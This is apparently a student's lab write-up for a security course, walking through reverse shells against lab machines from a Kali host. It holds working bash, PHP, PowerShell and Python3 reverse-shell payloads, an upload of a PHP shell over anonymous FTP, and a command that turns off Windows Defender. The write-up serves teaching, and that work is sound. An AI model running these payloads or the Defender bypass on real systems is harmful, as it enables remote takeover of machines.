# SEC-335 Lab 8.2 - Reverse Shells

> **Week 8 folder used:** `/home/wu/sec335/week8/`  
> **Target:** 10.0.5.25 (Pippen), 10.0.17.200 (Rocky), 10.0.17.53 (Windows VM)  
> **Attacker:** Kali Linux (10.0.17.24)

A reverse shell occurs when the target connects back to the attacker rather than the other way around. This works because firewall egress rules are almost always more permissive than ingress rules. This lab focused on using tools already on the target — bash, python3, php, and powershell — rather than uploading anything custom.

---

## 📋 Table of Contents

- [Bash Reverse Shell on Rocky Linux](#-bash-reverse-shell-on-rocky-linux)
- [Deliverable 1 — Wireshark Traffic Analysis](#-deliverable-1--wireshark-traffic-analysis)
- [Deliverable 2 — Reverse Shell via Pippen Webshell](#-deliverable-2--reverse-shell-via-pippen-webshell)
- [Deliverable 3 — Windows PowerShell Reverse Shell](#-deliverable-3--windows-powershell-reverse-shell)
- [Deliverable 4 — Python3 Reverse Shell](#-deliverable-4--python3-reverse-shell)
- [Reflection](#-reflection)

---

## 🐧 Bash Reverse Shell on Rocky Linux

### Step 1 — SSH into sec335-rocky

**Kali Terminal 1:**
```bash
ssh wu.dong@cyber.local@10.0.17.200
```

**Why I ran this:** I needed a shell on the target to run the reverse shell command from. You must use your cyber.local domain credentials to authenticate — username `wu.dong` and your Champlain domain password. On first connection SSH will show an ECDSA fingerprint warning, type `yes` to accept it.

**Result:** Authenticated with domain password. Prompt:
```
[wu.dong@cyber.local@sec335-rocky ~]$
```

---

### Step 2 — Identify Kali eth0 IP

**Kali Terminal 2:**
```bash
ip a
```

**Why I ran this:** I needed to know which IP to put in the reverse shell command so the target knows where to call back to. You must use the IP of the interface that is reachable from the target's network, otherwise the shell silently fails with no connection.

**Result:** Kali eth0 IP = `10.0.17.24`

---

### Step 3 — Start NC Listener

**Kali Terminal 2:**
```bash
nc -nlvp 4449
```

**Why I ran this:** The reverse shell needs something to connect to. The listener has to be running before the shell is triggered or the connection gets refused and the shell exits immediately.

**Result:** `listening on [any] 4449 ...`

---

### Step 4 — Execute Bash Reverse Shell

**sec335-rocky Terminal 1 (SSH session):**
```bash
/bin/bash -i >& /dev/tcp/10.0.17.24/4449 0>&1
```

**Why I ran this:** Bash has a built-in `/dev/tcp` virtual filesystem that opens a raw TCP socket. Redirecting all of bash's I/O through that socket creates a fully interactive shell over the network with no extra tools needed.

**Result:** Terminal 1 hangs. Terminal 2 receives:
```
connect to [10.0.17.24] from (UNKNOWN) [10.0.17.200] 60240
[wu.dong@cyber.local@sec335-rocky ~]$
```
<img width="684" height="60" alt="image" src="https://github.com/user-attachments/assets/dd14f9c1-a8d1-43b6-9183-e8d2ca8e548d" />

<img width="690" height="176" alt="image" src="https://github.com/user-attachments/assets/51338f7a-3b23-4c77-ae72-19b44363b4b5" />

---

## 📊 Deliverable 1 — Wireshark Traffic Analysis

### Step 1 — Start Wireshark with Capture Filter

**Kali GUI:**
```bash
wireshark &
```

Select the `eth0` interface, then set the capture filter before starting:
```
tcp port 4449
```

**Why I ran this:** The capture filter limits Wireshark to only traffic on port 4449 so the output stays clean. Wireshark has to be running before the shell is triggered to catch the full TCP handshake from the start.

**Result:** Wireshark starts capturing on eth0.

---

### Step 2 — Re-trigger the Reverse Shell and Run Commands

**sec335-rocky Terminal 1:**
```bash
/bin/bash -i >& /dev/tcp/10.0.17.24/4449 0>&1
```

**Kali Terminal 2 (nc session):**
```bash
pwd
whoami
ls /
```

**Why I ran this:** Running commands through the session generates bidirectional traffic in the capture to make the TCP stream readable and meaningful for the deliverable.

---

### Step 3 — Follow TCP Stream

**Kali GUI (Wireshark):**

Right-click any packet → **Follow → TCP Stream**

**Why I ran this:** Following the stream reassembles all the packets into a human-readable conversation showing exactly what was typed and what the target responded with.

**Result:** Stream window shows commands and output color-coded by direction. Red = Kali (sent), Blue = Rocky (received).

<img width="682" height="588" alt="image" src="https://github.com/user-attachments/assets/16bd91d9-b150-498a-bbeb-68379179b767" />

---

## 🌐 Deliverable 2 — Reverse Shell via Pippen Webshell

### Troubleshooting

- `simple-backdoor.php` returned 404 — not uploaded yet
- FTP returned `553 Could not create file` for `simple-backdoor.php` — server filtering by filename
- `prs2.php` had wrong IP (10.0.99.118) so the shell never connected
- Re-uploading `prs2.php` also returned 553 — file already existed and server blocked overwrite
- **Fix:** renamed locally to `wuprs.php` and uploaded successfully

---

### Step 1 — Create PHP Reverse Shell

**Kali Terminal 1:**
```bash
nano /home/wu/sec335/week8/prs2.php
```
```php
<?php
$sock = fsockopen("YOUR_KALI_IP", 4449);
$proc = proc_open("/bin/bash -i", array(0=>$sock, 1=>$sock, 2=>$sock), $pipes);
?>
```

**Why I ran this:** PHP's `fsockopen()` opens an outbound TCP connection and `proc_open()` attaches bash's I/O to that socket. When Apache executes the file it initiates the callback to Kali.

<img width="605" height="190" alt="image" src="https://github.com/user-attachments/assets/43e7a1b1-ca9a-4656-82e7-4c5d762ef265" />

---

### Step 2 — Rename the File

**Kali Terminal 1:**
```bash
mv /home/wu/sec335/week8/prs2.php /home/wu/sec335/week8/wuprs.php
```

**Why I ran this:** The FTP server was blocking uploads by filename. Renaming to a unique name bypassed the filter.

---

### Step 3 — Upload via Anonymous FTP

**Kali Terminal 1:**
```bash
ftp 10.0.5.25
```
```
Name: anonymous
Password: (anything)
```
```ftp
ftp> binary
ftp> cd upload
ftp> put wuprs.php
ftp> ls
ftp> bye
```

**Why I ran this:** Pippen's FTP server allows anonymous logins — meaning any username with any password works — and gives write access to `/upload`, which is also web-accessible. Uploading a PHP file there means Apache will execute it when requested.

**Result:** `226 Transfer complete`. File visible in `ls` output.

<img width="308" height="254" alt="image" src="https://github.com/user-attachments/assets/7843097e-e831-411f-aea1-5e1b0fc690e5" />

---

### Step 4 — Start NC Listener

**Kali Terminal 2:**
```bash
nc -nlvp 4449
```

**Why I ran this:** The PHP shell calls back immediately when Apache executes it. The listener must be ready before the file is requested.

**Result:** `listening on [any] 4449 ...`

<img width="483" height="115" alt="image" src="https://github.com/user-attachments/assets/691fe1bb-9006-43e7-a4ce-4b348e5cdebb" />

---

### Step 5 — Trigger the Reverse Shell

**Kali Terminal 1:**
```bash
curl http://10.0.5.25/upload/wuprs.php
```

**Why I ran this:** Requesting the PHP file causes Apache to execute it server-side as the apache user, which then opens the outbound connection back to Kali.

**Result:** Curl hangs — expected. The script is running and holding the connection open. Check Terminal 2.

<img width="359" height="100" alt="image" src="https://github.com/user-attachments/assets/3513880a-0d8f-44b0-9a7a-a46cfeb84070" />

---

### Step 6 — Verify Connection

**Kali Terminal 2 (nc session):**
```bash
whoami
id
```

**Result:**
```
connect to [10.0.17.24] from (UNKNOWN) [10.0.17.3] 38578
bash-4.2$ whoami
apache
```

<img width="541" height="277" alt="image" src="https://github.com/user-attachments/assets/3e22b85e-1244-4a38-b55f-232bf344059b" />

---

## 🪟 Deliverable 3 — Windows PowerShell Reverse Shell

### Step 1 — Start NC Listener

**Kali Terminal 1:**
```bash
nc -nlvp 4449
```

**Result:** `listening on [any] 4449 ...`

---

### Step 2 — Run Payload (Defender Blocks It)

**Windows VM — cmd.exe (not PowerShell window):**

Open `cmd.exe` via `Win+R → cmd → Enter`. It is important to use cmd.exe rather than a PowerShell window — pasting the payload directly into PowerShell strips the `$` variable signs before passing the string to the subprocess, causing syntax errors throughout the payload.
```cmd
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.24',4449);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

**Why I ran this:** Required to demonstrate that Defender detects and blocks the payload before disabling it. The blocked screenshot is the "unsuccessful execution" proof for the deliverable.

**Result:**
```
This script contains malicious content and has been blocked by your antivirus software.
FullyQualifiedErrorId: ScriptContainedMaliciousContent
```

<img width="687" height="114" alt="image" src="https://github.com/user-attachments/assets/2041cb37-798e-4ba3-9836-b74cc0da5fc7" />

---

### Step 3 — Disable Defender

**Windows VM — cmd.exe:**
```cmd
powershell -c "Set-MpPreference -DisableRealtimeMonitoring $true"
```

**Why I ran this:** Defender scans scripts as they load into memory and blocks known reverse shell signatures. Disabling real-time monitoring lets the payload execute before it gets flagged.

**Result:** Command completes silently. Defender real-time protection is now off.

---

### Step 4 — Re-run Payload

**Windows VM — cmd.exe:**

Same payload as Step 2.

**Result:**
```
connect to [10.0.17.24] from (UNKNOWN) [10.0.17.53] 62000
PS C:\Users\wu> whoami
eth-hack-win\wu
```
<img width="687" height="219" alt="image" src="https://github.com/user-attachments/assets/ea3e9404-8909-4331-9a07-6d27c1a91f36" />

<img width="689" height="480" alt="image" src="https://github.com/user-attachments/assets/e26d96a4-0d39-4590-84f4-d8607cfb5e6a" />

---

## 🐍 Deliverable 4 — Python3 Reverse Shell

### Step 1 — Start NC Listener

**Kali Terminal 1:**
```bash
nc -nlvp 4449
```

**Result:** `listening on [any] 4449 ...`

---

### Step 2 — SSH into Rocky

**Kali Terminal 2:**
```bash
ssh wu.dong@cyber.local@10.0.17.200
```

**Why I ran this:** Need to be on the Rocky target to run the Python3 payload from. Use your cyber.local credentials — username `wu.dong` and your Champlain domain password.

**Result:** `[wu.dong@cyber.local@sec335-rocky ~]$`

---

### Step 3 — Run Python3 Reverse Shell

**sec335-rocky Terminal 2 (SSH session):**
```bash
python3 -c 'import socket,subprocess,os; s=socket.socket(); s.connect(("10.0.17.24",4449)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); subprocess.call(["/bin/bash","-i"])'
```

**Why I ran this:** Python3 is pre-installed on Rocky. `os.dup2()` wires the socket file descriptor onto stdin (0), stdout (1), and stderr (2) so bash's I/O flows through the network connection automatically.

**Result:** Terminal 2 hangs. Terminal 1 receives:
```
connect to [10.0.17.24] from (UNKNOWN) [10.0.17.200] 60328
```

---

### Step 4 — Run id Command

**Kali Terminal 1 (nc session):**
```bash
id
```

**Why I ran this:** Confirms the identity and group memberships of the shell's current user on the target, proving the connection is live and running as the expected domain user.

**Result:**
```
uid=351401118(hermione.granger) gid=351400513(domain users) groups=351400513(domain users)
```
<img width="934" height="289" alt="image" src="https://github.com/user-attachments/assets/65d28e60-48f3-4a43-bdad-bb3daf68cf8e" />

---

## 💡 Reflection

- FTP servers may filter by filename rather than file type. Renaming `prs2.php` to `wuprs.php` bypassed the restriction entirely.
- Always confirm the correct Kali IP per subnet before putting it in a reverse shell payload. Using the wrong IP causes the shell to silently fail with no error.
- PowerShell payloads must be run from `cmd.exe`, not a PowerShell window, to prevent `$` variable stripping.
- Defender blocks known PowerShell reverse shell signatures at script load time. `Set-MpPreference -DisableRealtimeMonitoring $true` is the quickest lab bypass.
- The nc listener must always be started before triggering the shell. If nothing is listening, the connection is refused and the shell exits immediately.
- `curl` hanging when hitting a PHP reverse shell is expected — it means the session is active. Killing curl kills the shell.

---